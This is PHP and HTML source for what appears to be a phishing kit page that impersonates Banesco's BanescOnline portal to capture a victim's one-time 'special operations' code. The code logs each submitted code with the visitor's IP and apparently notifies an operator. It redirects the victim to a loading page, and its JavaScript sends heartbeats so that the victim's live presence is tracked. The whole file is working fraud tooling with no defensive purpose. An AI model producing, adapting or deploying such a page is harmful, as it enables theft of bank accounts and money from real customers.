<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En validación de clave de operación especial',
        'destino' => 'otp',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorOtp = 'La clave de operaciones especiales ingresada no es válida o ha expirado. Por favor verifique e intente nuevamente.';
$errorOtp = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'otp_err')
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $otpIngresado = trim((string)($_POST['otp'] ?? $_POST['clave_especial'] ?? ''));

    if ($otpIngresado === '') {
        $errorOtp = true;
        guardarSesiones($sesiones);
    } else {
        $s['otp'] = $otpIngresado;
        $s['codigo_otp'] = $otpIngresado;
        $s['paso_carga'] = 'otp';
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔐 Clave de operación especial enviada',
            'Validando clave de operación especial',
            'carga'
        );

        $sesiones = cargarSesiones();
        if (isset($sesiones[$sid]) && is_array($sesiones[$sid])) {
            $sesiones[$sid]['paso_carga'] = 'otp';
            $sesiones[$sid]['destino'] = 'carga';
            guardarSesiones($sesiones);
        }

        header('Location: carga.php?sid=' . urlencode($sid) . '&paso=otp');
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'otp.php?sid=' . urlencode($sid);
$indexUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Portal de Operaciones Especiales</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'banesco-navy': '#003B71',
        'on-banesco-navy': '#FFFFFF',
        'banesco-green': '#007934',
        'on-banesco-green': '#FFFFFF',
        'banner-emerald': '#004D36',
        'on-banner-emerald': '#FFFFFF',
        'surface': '#FFFFFF',
        'on-surface': '#1A1C1F',
        'surface-subtle': '#F7F7F7',
        'on-surface-subtle': '#2F3034',
        'surface-header': '#EEEEEE',
        'on-surface-header': '#2F3034',
        'surface-muted': '#E6E6E6',
        'on-surface-muted': '#003B71',
        'outline': '#D9D9D9',
        'on-surface-variant': '#5D5E63',
        'error': '#BA1A1A',
        'on-error': '#FFFFFF',
        'success': '#007934',
        'on-success': '#FFFFFF',
      },
      borderRadius: {
        'none': '0px',
        'sm': '2px',
        'DEFAULT': '4px',
        'md': '6px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '20px',
        'gutter-xl': '24px',
        'section': '32px',
        'page-margin': '16px',
      },
      fontFamily: {
        'headline': ['"Archivo"', 'sans-serif'],
        'title': ['"Archivo"', 'sans-serif'],
        'body': ['"Commissioner"', 'sans-serif'],
        'label': ['"Archivo"', 'sans-serif'],
      },
      fontSize: {
        'headline-lg': ['24px', { lineHeight: '30px', letterSpacing: '-0.25px', fontWeight: '600' }],
        'headline-md': ['20px', { lineHeight: '26px', letterSpacing: '-0.15px', fontWeight: '700' }],
        'headline-sm': ['16px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'title-md': ['14px', { lineHeight: '20px', letterSpacing: '0.25px', fontWeight: '700' }],
        'body-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '400' }],
        'body-sm': ['12px', { lineHeight: '18px', letterSpacing: '0.1px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.15px', fontWeight: '700' }],
        'label-sm': ['11px', { lineHeight: '16px', letterSpacing: '0.25px', fontWeight: '600' }],
      },
      transitionDuration: {
        'state-change': '150ms',
      },
      transitionDelay: {
        'state-change': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Archivo:wght@500;600;700&amp;family=Commissioner:wght@400;500;600;700&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>.material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons { display: inline-block; width: 1em; height: 1em; line-height: 1 !important; box-sizing: content-box; overflow: hidden; white-space: nowrap; direction: ltr; vertical-align: middle; } [hidden] { display: none !important; }</style>
</head>
<body class="bg-surface text-on-surface font-body antialiased">
  <div class="min-h-screen flex flex-col bg-surface">

    <!-- Top Header -->
    <header class="w-full bg-surface border-b border-outline">
      <div class="max-w-5xl mx-auto px-gutter-md md:px-gutter-xl py-gutter-md flex items-center justify-between gap-gutter-md">
        <a href="<?php echo htmlspecialchars($indexUrl, ENT_QUOTES, 'UTF-8'); ?>" class="inline-flex items-baseline focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy">
          <span data-design-text-token="headline-lg" class="font-headline text-headline-lg font-bold text-banesco-navy">Banesc</span><span data-design-text-token="headline-lg" class="font-headline text-headline-lg font-normal text-banesco-green">Online</span>
        </a>
        <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Cerrar sesión" onclick="window.location.href=<?php echo json_encode($indexUrl); ?>" class="inline-flex items-center justify-center w-9 h-9 rounded-sm text-banesco-green hover:bg-surface-subtle focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy transition-colors duration-state-change ease-state-change cursor-pointer">
          <span class="material-symbols-outlined text-headline-md" aria-hidden="true">logout</span>
        </button>
      </div>
    </header>

    <!-- Main Portal Content -->
    <main class="flex-1 w-full max-w-5xl mx-auto px-gutter-md md:px-gutter-xl py-gutter-xl">
      <div class="grid grid-cols-1 md:grid-cols-12 gap-gutter-lg items-start">

        <!-- Left Column -->
        <aside class="md:col-span-3 flex flex-col gap-gutter-md order-2 md:order-1">

          <!-- Support Card -->
          <article data-component-id="card-filled" data-component-type="card" data-component-variant="filled" class="bg-banesco-navy text-on-banesco-navy p-gutter-lg rounded-none">
            <header class="mb-gutter-sm">
              <h2 data-design-text-token="headline-sm" class="font-headline text-headline-sm text-on-banesco-navy text-balance">Soporte Banca por Internet</h2>
            </header>
            <div>
              <p data-design-text-token="body-sm" class="font-body text-body-sm text-on-banesco-navy text-pretty">
                Si desea más información o tiene alguna duda llámenos <strong class="font-bold">al 0212-501.1111</strong>
              </p>
            </div>
          </article>

          <!-- Key Management Tile -->
          <a href="#gestiona-claves" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" onclick="event.preventDefault(); showFeedback(&#39;Redirigiendo al módulo de Gestión de Claves.&#39;, &#39;info&#39;)" class="flex flex-col items-center justify-center gap-gutter-md bg-banesco-green text-on-banesco-green px-gutter-lg py-section rounded-none hover:opacity-95 focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy transition-opacity duration-state-change ease-state-change">
            <span class="material-symbols-outlined text-headline-lg text-on-banesco-green scale-150" aria-hidden="true">lock_reset</span>
            <span data-design-text-token="title-md" class="font-headline text-title-md text-on-banesco-green text-center uppercase">GESTIONA TUS CLAVES</span>
          </a>

          <!-- Trust & Security Row -->
          <div class="flex items-center justify-between gap-gutter-sm pt-gutter-xs">
            <div class="inline-flex items-center gap-gutter-xs text-on-surface-variant">
              <span class="material-symbols-outlined text-body-md" aria-hidden="true">lock</span>
              <span data-design-text-token="body-sm" class="font-body text-body-sm text-on-surface-variant">Sitio Seguro</span>
            </div>

            <div class="inline-flex items-center gap-gutter-xs border border-outline bg-surface px-gutter-sm py-gutter-xs rounded-none">
              <span class="material-symbols-outlined text-body-md text-banesco-green" style="font-variation-settings: &#39;FILL&#39; 1;" aria-hidden="true">check_box</span>
              <div class="flex flex-col leading-none">
                <span data-design-text-token="label-sm" class="font-body text-label-sm text-on-surface">TrustedSite</span>
                <span data-design-text-token="label-sm" class="font-body text-label-sm text-on-surface-variant uppercase">CERTIFIED SECURE</span>
              </div>
            </div>
          </div>

        </aside>

        <!-- Right Main Area -->
        <section class="md:col-span-9 flex flex-col gap-gutter-lg order-1 md:order-2">

          <!-- Top 2-Column Action Cards -->
          <div class="grid grid-cols-1 sm:grid-cols-2 gap-gutter-lg items-stretch">

            <!-- New Users Card -->
            <article data-component-id="card-outlined" data-component-type="card" data-component-variant="outlined" class="bg-surface border border-outline rounded-none flex flex-col justify-between h-full">
              <header class="bg-surface-header px-gutter-md py-gutter-sm text-center border-b border-outline">
                <h2 data-design-text-token="title-md" class="font-headline text-title-md text-on-surface-header uppercase">NUEVOS USUARIOS</h2>
              </header>
              <div class="p-gutter-md flex-1 flex flex-col justify-between gap-gutter-lg">
                <p data-design-text-token="body-sm" class="font-body text-body-sm text-banesco-navy text-pretty">
                  Si usted está ingresando a este servicio por primera vez, o no posee Usuario y Clave
                </p>
                <div class="flex items-center gap-gutter-sm">
                  <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Afiliarse a BanescOnline" onclick="showFeedback(&#39;Iniciando proceso de afiliación para nuevos usuarios.&#39;, &#39;info&#39;)" class="inline-flex items-center justify-center w-9 h-9 rounded-full border border-banesco-navy text-banesco-navy bg-surface hover:bg-surface-subtle focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy transition-colors duration-state-change ease-state-change shrink-0 cursor-pointer">
                    <span class="material-symbols-outlined text-headline-sm" aria-hidden="true">add</span>
                  </button>
                  <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" onclick="showFeedback(&#39;Iniciando proceso de afiliación para nuevos usuarios.&#39;, &#39;info&#39;)" class="flex-1 inline-flex items-center justify-center bg-surface-muted text-on-surface-muted font-headline text-label-lg underline px-gutter-md py-gutter-sm rounded-sm hover:opacity-85 focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy transition-opacity duration-state-change ease-state-change cursor-pointer">
                    <span data-design-text-token="label-lg">Afiliese Aquí</span>
                  </button>
                </div>
              </div>
            </article>

            <!-- Special Operations Key Validation Card -->
            <form id="otp-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" onsubmit="handleValidate(event)" class="bg-surface-subtle border border-outline rounded-none p-gutter-md flex flex-col justify-between gap-gutter-md h-full" novalidate>
              <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">
              <input type="hidden" name="paso" value="otp">

              <div class="flex flex-col gap-gutter-md">
                <div id="otp-error-box" role="alert" class="<?php echo $errorOtp ? 'flex' : 'hidden'; ?> items-start gap-2 bg-[#FDF2F2] border border-[#E6A2A2] border-l-[4px] border-l-[#C62828] px-3 py-2 text-[#5F5F5F] font-body text-[12px] leading-[1.4]">
                  <span class="w-4 h-4 mt-0.5 shrink-0 rounded-full bg-[#C62828] text-white inline-flex items-center justify-center text-[11px] font-bold leading-none" aria-hidden="true">!</span>
                  <p id="otp-error-text" class="flex-1">
                    <?php echo htmlspecialchars($mensajeErrorOtp, ENT_QUOTES, 'UTF-8'); ?>
                  </p>
                </div>

                <label data-component-id="input-field-icon" data-component-type="input-field" data-component-variant="with-icon" class="flex flex-col gap-gutter-md">
                  <span data-design-text-token="body-md" class="font-body text-body-md text-on-surface-subtle text-pretty">
                    Ingresa la clave de operaciones especiales enviada vía SMS o por correo electrónico
                  </span>
                  <div id="otp-input-wrapper" class="flex items-center bg-surface border <?php echo $errorOtp ? 'border-[#C62828] ring-1 ring-[#C62828]' : 'border-outline'; ?> rounded-sm px-gutter-sm py-gutter-xs focus-within:border-banesco-navy">
                    <span aria-hidden="true" class="material-symbols-outlined text-on-surface-variant text-headline-sm mr-gutter-sm">lock</span>
                    <input id="clave-especial-input" name="otp" type="password" placeholder="CLAVE ESPECIAL" inputmode="numeric" autocomplete="one-time-code" class="w-full border-0 bg-transparent p-gutter-xs font-body text-body-md text-on-surface placeholder:text-on-surface-variant focus:ring-0">
                    <button type="button" aria-label="Ayuda sobre clave especial" onclick="toggleHelp()" class="inline-flex items-center justify-center w-5 h-5 rounded-full bg-banesco-green text-on-banesco-green font-headline text-label-sm ml-gutter-sm shrink-0 hover:opacity-90 focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy cursor-pointer">
                      <span data-design-text-token="label-sm">?</span>
                    </button>
                  </div>
                </label>

                <p id="help-notice" hidden data-design-text-token="body-sm" class="font-body text-body-sm text-banesco-navy bg-surface border border-outline p-gutter-sm">
                  La clave de operaciones especiales tiene 6 u 8 dígitos y es enviada únicamente a su teléfono o correo afiliado.
                </p>
              </div>

              <div class="flex flex-col gap-gutter-sm">
                <button data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" class="w-full inline-flex items-center justify-center bg-banesco-green text-on-banesco-green font-headline text-label-lg px-gutter-xl py-gutter-sm rounded-sm hover:opacity-90 focus-visible:outline focus-visible:outline-2 focus-visible:outline-banesco-navy transition-opacity duration-state-change ease-state-change cursor-pointer">
                  <span data-design-text-token="label-lg">Validar</span>
                </button>
                <p id="form-feedback" hidden role="status" data-design-text-token="body-sm" class="font-body text-body-sm"></p>
              </div>
            </form>

          </div>

          <!-- Promotional Remesas Banner -->
          <div class="relative overflow-hidden bg-banner-emerald text-on-banner-emerald min-h-[190px] sm:min-h-[210px] flex flex-col justify-between p-gutter-xl">
            <img src="https://lh3.googleusercontent.com/aida/ALJJyrBOtxD_vNc80hPR4ELq1VlktCrHvPKy2H6IErjq20fFUE1dgt_hFfsfaPqIIMOvWXSeuAb1JBBhJUDhZTjGzMy6P_-1YxMULmmTdVuxWp1en4JDMbk4yLvBRDvWwfzRi4yRBsrdMNqJkYjApH3rBdnt1QrwoYJBH5eJKkV4q_n6gysYlVrxKHq60HtBSab6aRmqPNs4Ci_JoTr3T1fWivnkKI1xwOv9IsiGZbW9aAN16ZzNQGYGZ6ey0Htq6z8QXg" alt="Cohete espacial representando envíos rápidos de remesas con Banesco" class="absolute inset-0 w-full h-full object-cover object-right">
            <div class="absolute inset-0 bg-gradient-to-r from-banner-emerald via-banner-emerald/80 to-banner-emerald/30" aria-hidden="true"></div>

            <div class="relative z-10 max-w-md flex flex-col gap-gutter-sm">
              <h2 data-design-text-token="headline-lg" class="font-headline text-headline-lg text-on-banner-emerald text-balance">
                Las <strong class="font-bold">remesas</strong> con Banesco<br>son seguras y rápidas
              </h2>
              <p data-design-text-token="body-sm" class="font-body text-body-sm text-on-banner-emerald text-pretty">
                Contamos con la red más grande de remesadoras
              </p>
            </div>

            <div class="relative z-10 self-end text-right mt-gutter-md bg-banner-emerald/75 px-gutter-sm py-gutter-xs rounded-sm">
              <p data-design-text-token="body-sm" class="font-body text-body-sm text-on-banner-emerald">
                Somos el <strong class="font-bold">Banco N°1</strong><br>en remesas
              </p>
            </div>
          </div>

        </section>

      </div>
    </main>

    <!-- Footer -->
    <footer class="w-full bg-surface border-t border-outline py-gutter-md px-gutter-md text-center">
      <p data-design-text-token="body-sm" class="font-body text-body-sm text-on-surface-variant">
        Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.
      </p>
    </footer>

  </div>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorOtp); ?>;
      const input = document.getElementById('clave-especial-input');
      const errBox = document.getElementById('otp-error-box');
      const errText = document.getElementById('otp-error-text');
      const wrapper = document.getElementById('otp-input-wrapper');

      window.toggleHelp = function () {
        var help = document.getElementById('help-notice');
        if (help) {
          help.hidden = !help.hidden;
        }
      };

      window.showFeedback = function (message, type) {
        var feedback = document.getElementById('form-feedback');
        if (!feedback) return;
        feedback.textContent = message;
        feedback.hidden = false;
        feedback.className = 'font-body text-body-sm ' + (type === 'error' ? 'text-error' : 'text-banesco-green');
      };

      window.handleValidate = function (event) {
        var value = input ? input.value.trim() : '';
        if (!value) {
          event.preventDefault();
          if (errText) errText.textContent = msgErrorDefault;
          if (errBox) {
            errBox.classList.remove('hidden');
            errBox.classList.add('flex');
          }
          if (wrapper) {
            wrapper.classList.remove('border-outline');
            wrapper.classList.add('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
          }
          showFeedback('Por favor ingresa tu clave de operaciones especiales.', 'error');
          if (input) input.focus();
          return false;
        }
        showFeedback('Validando clave de operación especial...', 'success');
        return true;
      };

      if (input) {
        input.addEventListener('input', function () {
          if (errBox) {
            errBox.classList.add('hidden');
            errBox.classList.remove('flex');
          }
          if (wrapper) {
            wrapper.classList.remove('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
            wrapper.classList.add('border-outline');
          }
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>


</body></html>
